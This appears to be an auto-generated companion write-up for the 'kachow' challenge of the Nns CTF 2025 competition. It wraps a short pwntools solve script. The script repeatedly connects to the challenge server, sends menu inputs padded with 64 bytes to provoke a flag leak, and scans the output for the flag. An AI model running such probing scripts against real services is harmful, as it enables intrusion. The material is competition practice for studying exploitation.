# writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ABF874DFA5D03BB6`
> Repository: norske-nokkelsnikere/nns-ctf-2025
> Original path: challenges/community/kachow/writeup/solve.py
> Source: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/challenges/community/kachow/writeup/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Nns CTF 2025
**Difficulty:** 

## Description

la denne kjøre noen runder så skal den finne flagg til slutt # io = process()

## Concept

la denne kjøre noen runder så skal den finne flagg til slutt # io = process()

## Objective

Use the documented writeup script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- writeup
- miscellaneous

## Tools

pwntools

## Phases

### analysis: Review the documented script

la denne kjøre noen runder så skal den finne flagg til slutt # io = process()

**Expected:** The script's inputs and assumptions match the target.

### exploitation: writeup

Run the documented writeup script with challenge-specific values.

```python
from pwn import *
import time

elf = context.binary = ELF("kachow")

context.log_level = "error"

# la denne kjøre noen runder så skal den finne flagg til slutt
for i in range(100):
    # io = process()
    io = remote(
        "56e53409-98b8-48f2-9e6d-a128d5f69d58.chall.dev.nnsc.tf", 41337, ssl=True
    )
    io.sendline((b"3\n1\n" + b"a" * 64 + b"\n2\n") * 100)
    print(i)

    time.sleep(1.5)
    res = set(io.clean().splitlines())

    for i in res:
        if b"{" in i:
            print(f"[*] potential flag found: {i}")

    io.close()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `norske-nokkelsnikere/nns-ctf-2025`
- Path: `challenges/community/kachow/writeup/solve.py`
- Commit: `809215777309f17e658dcace45992410ed3f9883`
- URL: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/challenges/community/kachow/writeup/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
